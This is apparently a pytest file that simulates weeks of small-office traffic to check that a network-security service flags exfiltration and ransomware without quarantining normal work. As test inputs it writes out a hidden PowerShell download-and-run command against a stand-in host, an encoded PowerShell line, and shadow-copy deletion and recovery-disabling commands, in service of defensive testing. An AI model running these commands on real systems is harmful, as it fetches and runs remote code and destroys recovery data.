"""Weeks of pretend work, and then attacks, through the real SmartSecurity service (tests/smartsim.py plays the network and the watchers; the service, the rules and the behaviour engine are
the real ones).

What must hold:
  * ORDINARY WORK IS NEVER INTERRUPTED. An office worker, a developer, a designer who sends gigabytes to clients, a backup server that reaches every computer each night and a kiosk live for
    two weeks (set VMOS_SMART_SIM_DAYS for more): browsing, mail, video meetings, cloud sync, Windows Update Tuesday, builds, nightly backups. Not one of them is ever cut off, and the
    administrator is asked for a decision only a handful of times in all;
  * and then every attack is seen: Calculator sending data, Explorer sending data to a strange place, a script pushing files to a new address, a tool downloaded today uploading to the company's
    own cloud, a slow leak in small pieces, data gathered from the file server and then sent out, a hidden sender, and ransomware at work.

Everything is seeded, so a failure repeats exactly."""
import os
import random
import zlib

import pytest

from conftest import ADM
from smartsim import GB, KB, MB, World
from test_console_api import site            # noqa: F401,F811  (fixture)

DAYS = int(os.environ.get("VMOS_SMART_SIM_DAYS", "14"))
STEP = 300
T0 = 1_800_000_000.0 - (1_800_000_000.0 % 86400) + 4 * 86400         # a Monday, midnight
SITES = [f"site{i}.example" for i in range(300)] + ["www.google.com", "www.bbc.co.uk", "en.wikipedia.org", "www.linkedin.com", "www.youtube.com", "news.example.org", "intranet-wiki.example.net"]


def ip_of(name: str, turn: int = 0) -> str:
    """A steady public address for a name (four of them, taken in turn, the way big sites answer)."""
    h = zlib.crc32(f"{name}#{turn % 4}".encode())
    return f"{(23, 34, 45, 52, 64, 82, 104, 140, 151, 185)[h % 10]}.{(h >> 8) % 250 + 1}.{(h >> 16) % 250 + 1}.{(h >> 24) % 250 + 1}"


class Office:
    """Five machines of a small business, living their days."""

    def __init__(self, sm, core, learn_hours=48):
        self.w = World(sm, core, start=T0, learn_hours=learn_hours)
        self.sm, self.rnd = sm, random.Random(int(os.environ.get("VMOS_SMART_SIM_SEED", "2026")))
        m = self.w.machine
        self.desk, self.dev, self.design, self.backup, self.kiosk = m("Front desk"), m("Developer"), m("Design studio"), m("Backup server", watcher=False), m("Kiosk", watcher=False)
        self.pcs = [self.desk, self.dev, self.design]
        self.day = 0
        self.decisions, self.cut_off, self.alerts = [], [], []
        self.turn = 0

    # -- what people and programs do ---------------------------------------------------------------------------------------------------------------------------
    def web(self, vid, n, proc="chrome.exe"):
        for _ in range(n):
            self.turn += 1
            name = self.rnd.choice(SITES[:40]) if self.rnd.random() < 0.8 else self.rnd.choice(SITES) if self.rnd.random() < 0.9 else f"new{self.rnd.randrange(10 ** 6)}.example"
            self.w.send(vid, proc, ip_of(name, self.turn), self.rnd.randrange(20 * KB, 600 * KB), self.rnd.randrange(200 * KB, 9 * MB), host=name)

    def windows(self, vid, hour, weekday):
        s = self.w.send
        s(vid, "svchost.exe", ip_of("settings-win.data.microsoft.com", self.turn), 30 * KB, 80 * KB, host="settings-win.data.microsoft.com")
        if self.rnd.random() < 0.15:
            s(vid, "explorer.exe", ip_of("substrate.office.com", self.turn), 40 * KB, self.rnd.randrange(100 * KB, 900 * KB), host="substrate.office.com")
        if self.rnd.random() < 0.05:
            s(vid, "explorer.exe", ip_of("ocsp.digicert.com"), 2 * KB, 6 * KB, host="ocsp.digicert.com", port=80)
        if self.rnd.random() < 0.02:
            s(vid, "calc.exe", ip_of("finance.services.microsoft.com"), 4 * KB, 40 * KB, host="finance.services.microsoft.com")
        if self.rnd.random() < 0.03:
            s(vid, "explorer.exe", "20.190.%d.%d" % (self.rnd.randrange(250), self.rnd.randrange(1, 250)), 6 * KB, 30 * KB)           # a Microsoft address whose name the watcher missed
        if weekday == 1 and 10 <= hour < 12:                                                        # Windows Update Tuesday: a lot comes in, and some is shared out to other PCs on the Internet
            s(vid, "svchost.exe", ip_of("dl.delivery.mp.microsoft.com", self.turn), 600 * KB, self.rnd.randrange(40 * MB, 160 * MB), host="dl.delivery.mp.microsoft.com", key="wu")
            for _ in range(3):
                s(vid, "svchost.exe", "%d.%d.%d.%d" % (self.rnd.choice((73, 86, 92, 109)), self.rnd.randrange(250), self.rnd.randrange(250), self.rnd.randrange(1, 250)), self.rnd.randrange(2 * MB, 12 * MB), 200 * KB, port=7680)
            s(vid, "tiworker.exe", ip_of("download.windowsupdate.com"), 100 * KB, 30 * MB, host="download.windowsupdate.com", path="C:\\Windows\\WinSxS\\tiworker.exe")

    def worker(self, vid, hour, weekday):
        s = self.w.send
        self.web(vid, self.rnd.randrange(2, 8))
        s(vid, "outlook.exe", ip_of("outlook.office365.com", self.turn), self.rnd.randrange(50 * KB, 3 * MB), self.rnd.randrange(200 * KB, 9 * MB), host="outlook.office365.com", key="mail")
        if self.rnd.random() < 0.2:
            s(vid, "onedrive.exe", ip_of("acme-my.sharepoint.com", self.turn), self.rnd.randrange(1 * MB, 120 * MB), self.rnd.randrange(100 * KB, 6 * MB), host="acme-my.sharepoint.com")
        if (self.day + hour) % 3 == 0 and 14 <= hour < 15:                                         # a video meeting: a lot both ways, through a relay nobody has a name for
            relay = "52.112.%d.%d" % ((self.day * 7) % 250, 9)
            s(vid, "teams.exe", relay, self.rnd.randrange(18 * MB, 30 * MB), self.rnd.randrange(20 * MB, 36 * MB), proto="udp", port=3478, key="meet")
        elif hour == 15:
            self.w.close(vid, "meet")

    def developer(self, vid, hour, weekday):
        s = self.w.send
        self.web(vid, self.rnd.randrange(1, 6))
        if self.rnd.random() < 0.25:
            s(vid, "git.exe", ip_of("github.com", self.turn), self.rnd.randrange(200 * KB, 140 * MB), self.rnd.randrange(100 * KB, 30 * MB), host="github.com", path="C:\\Program Files\\Git\\cmd\\git.exe")
        if self.rnd.random() < 0.2:
            s(vid, "python.exe", ip_of("files.pythonhosted.org", self.turn), 80 * KB, self.rnd.randrange(1 * MB, 90 * MB), host="files.pythonhosted.org", path="C:\\Program Files\\Python312\\python.exe")
        if self.rnd.random() < 0.1:
            s(vid, "node.exe", ip_of("registry.npmjs.org", self.turn), 200 * KB, self.rnd.randrange(5 * MB, 200 * MB), host="registry.npmjs.org", path="C:\\Program Files\\nodejs\\node.exe")
        if self.rnd.random() < 0.3:
            s(vid, "python.exe", ip_of("api.openai.com"), 300 * KB, 900 * KB, host="api.openai.com", path="C:\\Program Files\\Python312\\python.exe")
        for k in range(4):                                                                         # four servers it looks after, over SSH
            s(vid, "ssh.exe", f"185.199.{k}.10", 60 * KB, 400 * KB, port=22, key=f"ssh{k}", path="C:\\Windows\\System32\\OpenSSH\\ssh.exe")
        if self.rnd.random() < 0.05:
            s(vid, "docker.exe", ip_of("registry-1.docker.io", self.turn), 1 * MB, self.rnd.randrange(200 * MB, 1200 * MB), host="registry-1.docker.io", path="C:\\Program Files\\Docker\\docker.exe")

    def designer(self, vid, hour, weekday):
        s = self.w.send
        self.web(vid, self.rnd.randrange(2, 6))
        s(vid, "outlook.exe", ip_of("outlook.office365.com", self.turn), self.rnd.randrange(50 * KB, 3 * MB), self.rnd.randrange(200 * KB, 9 * MB), host="outlook.office365.com", key="mail")
        if weekday in (1, 3) and hour == 16:                                                       # sends the week's work to a client: one to two gigabytes, through the browser
            where = "send.transfer-example.com" if self.day < 6 else f"portal.client{self.day}.example"
            s(vid, "chrome.exe", ip_of(where), self.rnd.randrange(80 * MB, 170 * MB), 2 * MB, host=where, key="send")
        elif hour == 17:
            self.w.close(vid, "send")
        if self.rnd.random() < 0.1:
            s(vid, "creativecloud.exe", ip_of("cc-api-storage.adobe.io", self.turn), self.rnd.randrange(5 * MB, 300 * MB), self.rnd.randrange(1 * MB, 80 * MB), host="cc-api-storage.adobe.io", path="C:\\Program Files\\Adobe\\Creative Cloud\\creativecloud.exe")

    def night_backup(self, hour, step_in_hour):
        s = self.w.send
        if hour == 1:                                                                              # every night: fetch from twelve computers on the office network, then send it all to the backup bucket
            for k in range(12):
                s(self.backup, "", f"192.168.1.{20 + k}", 3 * MB, self.rnd.randrange(20 * MB, 60 * MB), port=445, key=f"smb{k}")
        elif hour == 2:
            for k in range(12):
                self.w.close(self.backup, f"smb{k}")
            s(self.backup, "", ip_of("acme-backups.s3.amazonaws.com", step_in_hour), self.rnd.randrange(300 * MB, 600 * MB), 4 * MB, key="up")
        elif hour == 3:
            self.w.close(self.backup, "up")

    # -- time ---------------------------------------------------------------------------------------------------------------------------------------------------
    def administrator(self):
        """Once each working morning: looks at the alerts on healthy machines and says "this is normal for us". Every such decision is counted: they must stay few."""
        for f in [f for f in self.sm.flags() if not f["closed"] and not f["test"]]:
            self.decisions.append((self.day, f["name"], f["state"], f["rules"]))
            self.sm.dismiss(ADM, f["id"], learn=True)

    def live(self, days, attack=None):
        for _ in range(days):
            weekday = self.day % 7
            for step in range(86400 // STEP):
                hour = step * STEP // 3600
                if weekday < 5 and hour == 9 and step % 12 == 0:
                    self.administrator()
                for vid in self.pcs:
                    self.windows(vid, hour, weekday)
                if weekday < 5 and 8 <= hour < 18:
                    self.worker(self.desk, hour, weekday)
                    self.developer(self.dev, hour, weekday)
                    self.designer(self.design, hour, weekday)
                    self.web(self.kiosk, self.rnd.randrange(0, 4))
                self.night_backup(hour, step % 12)
                if attack:
                    attack(self, hour, step)
                before = {v for v in self.w.ip if self.sm.is_quarantined(v)}
                seen = {f["id"] for f in self.sm.flags()}
                self.w.step(STEP)
                self.cut_off += [(self.day, hour, v) for v in self.w.ip if self.sm.is_quarantined(v) and v not in before]
                self.alerts += [(self.day, hour, f["name"], f["state"], f["rules"]) for f in self.sm.flags() if f["id"] not in seen and not f["test"]]
            self.day += 1

    def name(self, vid):
        return next(m["name"] for m in self.sm.machines() if m["vid"] == vid)


@pytest.fixture(scope="module")
def office(tmp_path_factory):
    """One business, built once: two weeks of ordinary life. The tests below look at it and then attack it, one after the other, in the order they are written."""
    import threading
    from conftest import VOL
    from test_console_api import Echo, EchoHandler, FakeRuntime
    from vmos.config import Config
    from vmos.core import VMOS
    tmp = tmp_path_factory.mktemp("office")
    cfg = Config(vault_dir=tmp / "vault", run_dir=tmp / "run", ram_dir=tmp / "ram", backup_dir=tmp / "bk", images_dir=tmp / "images", images_incoming_dir=tmp / "images-incoming", cache_dir=tmp / "cache",
                 catalog_extra=tmp / "none.json", net_mode="none", kdf_t=1, kdf_m=1024, kdf_p=1, vuln_auto=False)
    srv = Echo(("127.0.0.1", 0), EchoHandler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    core = VMOS(cfg, runtime=FakeRuntime(cfg, srv.server_address[1]))
    core.init(VOL, ADM)
    o = Office(core.smart, core)
    o.live(DAYS)
    yield o
    core.lock()
    srv.shutdown()


def test_weeks_of_ordinary_work_never_cut_a_machine_off_and_ask_the_administrator_for_very_little(office):
    o = office
    print(f"\n{DAYS} days, {len(o.w.ip)} machines: cut off {len(o.cut_off)}, alerts {len(o.alerts)}, decisions asked of the administrator {len(o.decisions)}")
    for d in o.decisions:
        print("   decision:", d)
    assert o.cut_off == [], o.cut_off                                                           # the one thing that must never happen to a healthy machine
    assert not any(o.sm.is_quarantined(v) for v in o.w.ip)
    assert len(o.decisions) <= 8, o.decisions                                                   # a handful in the first two weeks, for five machines: it asks ONCE about each machine's big upload place
    asked = [(d[1], tuple(d[3])) for d in o.decisions]
    assert len(asked) == len(set(asked)) or len(asked) - len(set(asked)) <= 1, o.decisions      # ...and does not ask the same thing about the same machine again
    assert len([d for d in o.decisions if d[0] >= 14]) <= 2, o.decisions                        # ...and next to nothing once those two weeks are over (run it with VMOS_SMART_SIM_DAYS=30)


def test_every_machine_has_a_picture_of_its_normal_life(office):
    o = office
    desk = {r["app"]: r for r in o.sm.picture(o.desk)["rows"]}
    assert desk[""]["settled"] and "office365.com" in " ".join(desk[""]["usual"])
    assert desk["calc.exe"]["usual"] == ["microsoft.com"] and desk["calc.exe"]["kind"] == "a small Windows tool"
    assert "sharepoint.com" in " ".join(desk["onedrive.exe"]["usual"])
    assert {"git.exe", "python.exe", "ssh.exe"} <= {r["app"] for r in o.sm.picture(o.dev)["rows"]}
    assert o.sm.picture(o.backup)["rows"][0]["name"] == "The whole machine" and len(o.sm.picture(o.backup)["rows"]) == 1      # no watcher there: the machine's own picture only
    back = o.sm.ps.get(o.backup)["m"]
    assert any(g.startswith("n:acme-backups") or g.startswith("net:") for g in back["g"]) and back["days"] >= DAYS - 1
    assert o.sm.fleet["a"]["outlook.exe"]["n"] >= 2                                             # and the business as a whole knows what Outlook does
    import json
    assert all(len(json.dumps(o.sm.ps.get(v))) < 400_000 for v in o.w.ip)                       # the pictures stay small


def attack(o, vid, fn, steps=1, **kw):
    """One attack, in `steps` five-minute looks while ordinary work goes on. Returns the state the machine ends in."""
    for k in range(steps):
        o.windows(vid, 11, 2)
        if vid in (o.desk, o.design):
            o.worker(vid, 11, 2) if vid == o.desk else o.designer(vid, 11, 2)
        fn(k)
        o.w.step(STEP, **kw)
    return o.w.state(vid)


def release(o, vid):
    if o.sm.is_quarantined(vid):
        o.sm.release(ADM, vid, learn=False)
    for f in [f for f in o.sm.flags() if f["vid"] == vid and not f["closed"]]:
        o.sm.dismiss(ADM, f["id"], learn=False)


def test_calculator_sending_data_is_cut_off(office):
    o = office
    assert attack(o, o.desk, lambda k: o.w.send(o.desk, "calc.exe", "203.0.113.9", 3 * MB, 20 * KB, host="rates-cdn.top")) == "quarantined"
    r = o.w.reasons(o.desk)
    assert any("Calculator" in x["text"] and "rates-cdn.top" in x["text"] for x in r), r
    release(o, o.desk)


def test_calculator_asking_for_far_more_than_it_needs_is_a_serious_warning_and_cut_off_with_one_more_sign(office):
    o = office
    assert attack(o, o.design, lambda k: o.w.send(o.design, "calc.exe", ip_of("finance.services.microsoft.com"), 30 * KB, 60 * MB, host="finance.services.microsoft.com")) == "suspicious"
    assert "pol:more-than-needed" in o.w.rules(o.design)
    hidden = dict(cmds=[{"proc": "powershell.exe", "cmd": "powershell -w hidden -enc " + "QQBB" * 15}])
    assert attack(o, o.design, lambda k: o.w.send(o.design, "calc.exe", ip_of("finance.services.microsoft.com"), 30 * KB, 60 * MB, host="finance.services.microsoft.com"), only=o.design, **hidden) == "suspicious"
    assert {"cmd:encoded-ps", "pol:more-than-needed"} <= set(o.w.rules(o.design))                  # with a hidden, encoded command on top: two middling signs. Told, not cut off (management tools hide and encode too)
    fetch = dict(cmds=[{"proc": "powershell.exe", "cmd": "powershell -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString('http://cdn.rates-update.top/a')\""}])
    assert attack(o, o.design, lambda k: o.w.send(o.design, "calc.exe", ip_of("finance.services.microsoft.com"), 30 * KB, 60 * MB, host="finance.services.microsoft.com"), only=o.design, **fetch) == "quarantined"
    release(o, o.design)                                                                        # code fetched from a throw-away name and run from memory: that settles it


def test_explorer_at_a_strange_place_warns_and_explorer_sending_data_there_is_cut_off(office):
    o = office
    assert attack(o, o.desk, lambda k: o.w.send(o.desk, "explorer.exe", "203.0.113.50", 9 * KB, 30 * KB, host="files-sync-update.top")) == "suspicious"       # it only looked: a warning
    assert "never-net" in o.w.rules(o.desk) and "pol:out-of-place" not in o.w.rules(o.desk)
    assert attack(o, o.desk, lambda k: o.w.send(o.desk, "explorer.exe", "203.0.113.50", 400 * KB, 30 * KB, host="files-sync-update.top")) == "quarantined"     # it sent something: two signs
    assert {"never-net", "pol:out-of-place"} <= set(o.w.rules(o.desk))
    release(o, o.desk)


def test_a_script_pushing_files_to_a_new_address_is_cut_off(office):
    o = office
    assert attack(o, o.dev, lambda k: o.w.send(o.dev, "powershell.exe", "198.51.100.77", 300 * MB, 2 * MB, key="x")) == "quarantined"
    assert any("PowerShell" in x["text"] and "300 MB" in x["text"] for x in o.w.reasons(o.dev))
    o.w.close(o.dev, "x")
    release(o, o.dev)


def test_a_tool_downloaded_today_uploading_to_the_companys_own_cloud_is_cut_off(office):
    o = office
    up = lambda k: o.w.send(o.desk, "rclone.exe", ip_of("acme-my.sharepoint.com"), 400 * MB, 3 * MB, host="acme-my.sharepoint.com", path="C:\\Users\\sam\\Downloads\\rclone.exe", signed=False, key="rc")       # noqa: E731
    assert attack(o, o.desk, up) == "quarantined"                                               # the place is the company's own, the amount is ordinary for OneDrive: the program is what is wrong
    assert any("rclone.exe" in x["text"] for x in o.w.reasons(o.desk))
    o.w.close(o.desk, "rc")
    release(o, o.desk)


def test_a_slow_leak_in_small_pieces_is_noticed_within_hours(office):
    o = office
    leak = lambda k: o.w.send(o.design, "sync-helper.exe", "198.51.100.200", 9 * MB, 100 * KB, host="cdn-assets.quiet-drop.example", path="C:\\Program Files\\Helper\\sync-helper.exe")       # noqa: E731
    states = [attack(o, o.design, leak) for _ in range(36)]                                     # three hours, nine megabytes every five minutes: no five minutes is remarkable
    assert "quarantined" not in states and states[-1] == "suspicious"
    assert "pol:slow-leak" in o.w.rules(o.design) and any("small pieces" in x["text"] for x in o.w.reasons(o.design))
    assert states.index("suspicious") <= 24                                                     # noticed within two hours
    release(o, o.design)


def test_data_gathered_from_the_file_server_and_then_sent_out_is_seen_even_without_a_watcher(office):
    o = office
    k = o.kiosk
    o.w.send(k, "", "192.168.1.5", 20 * MB, 5 * GB, port=445)
    o.w.step(STEP)
    o.w.send(k, "", "198.51.100.150", 900 * MB, 4 * MB)
    o.w.step(STEP)
    assert {"pol:collection", "pol:new-place", "pol:chain"} <= set(o.w.rules(k)) and o.w.state(k) == "suspicious"      # no program is known here, so nothing is cut off: a clear warning
    assert any("data theft looks like" in x["text"] for x in o.w.reasons(k))
    release(o, k)


def test_data_spread_thinly_over_many_new_places_is_seen_as_a_whole(office):
    o = office
    k = o.kiosk
    for n in range(8):                                                                          # 90 MB to two different new addresses every five minutes: no single one is remarkable
        o.w.send(k, "", f"198.51.{n}.9", 90 * MB, 1 * MB)
        o.w.send(k, "", f"203.0.{n}.9", 90 * MB, 1 * MB)
        o.w.step(STEP)
    assert "pol:spread" in o.w.rules(k) and o.w.state(k) == "suspicious" and any("many doors" in x["text"] for x in o.w.reasons(k))
    release(o, k)


def test_a_sender_that_no_program_owns_up_to_counts_together_with_other_signs(office):
    o = office
    assert attack(o, o.desk, lambda k: o.w.send(o.desk, "ghost.exe", "198.51.100.90", 2 * GB, 9 * MB, hidden=True, key="g")) in ("suspicious", "critical")
    assert {"pol:hidden-sender", "pol:new-place"} <= set(o.w.rules(o.desk)) and not o.sm.is_quarantined(o.desk)
    o.w.close(o.desk, "g")
    release(o, o.desk)


def test_ransomware_at_work_is_cut_off_and_frozen_at_once(office, monkeypatch):
    o = office
    froze = []
    monkeypatch.setattr(o.sm.c, "suspend_active", lambda vid=None: froze.append(vid))
    o.w.step(STEP, decoys=[{"name": "Passwords - backup.txt", "what": "renamed"}], files={"renamed_per_min": 300, "new_ext": [".lockbit"]})
    assert all(o.sm.is_quarantined(v) for v in o.pcs)                                           # every machine whose watcher reported it, whatever the brake says about cutting several off at once
    import time
    end = time.time() + 5
    while time.time() < end and len(froze) < 3:
        time.sleep(0.05)
    assert sorted(froze) == sorted(o.pcs)
    for v in o.pcs:
        release(o, v)


def test_after_all_that_ordinary_work_still_runs_undisturbed(office):
    o = office
    before = (len(o.cut_off), len(o.decisions))
    o.live(2)
    assert len(o.cut_off) == before[0], o.cut_off[before[0]:]                                   # what the administrator let back out is not cut off again for carrying on as before
    assert len(o.decisions) - before[1] <= 2, o.decisions[before[1]:]


def test_an_attack_during_the_learning_time_warns_and_a_fatal_sign_still_acts(site):
    app, op, core, g = site
    o = Office(core.smart, core)
    o.live(1)                                                                                   # the first day of a new installation
    assert attack(o, o.dev, lambda k: o.w.send(o.dev, "powershell.exe", "198.51.100.77", 300 * MB, 2 * MB, key="x")) == "critical"       # told at once, in full...
    assert not o.sm.is_quarantined(o.dev) and "learning" in next(f for f in o.sm.flags() if f["vid"] == o.dev)["why"]                    # ...but a machine is not cut off on a judgement call in its first two days
    o.w.step(STEP, cmds=[{"proc": "cmd.exe", "cmd": "vssadmin delete shadows /all /quiet"}])
    assert not o.sm.is_quarantined(o.dev)                                                       # one such command is a strong sign, and a strong sign still waits during the learning time...
    o.w.step(STEP, cmds=[{"proc": "cmd.exe", "cmd": "vssadmin delete shadows /all /quiet"}, {"proc": "cmd.exe", "cmd": "bcdedit /set {default} recoveryenabled no"}])
    assert o.sm.is_quarantined(o.dev)                                                           # ...restore points deleted AND recovery switched off: a sign only an attack makes is
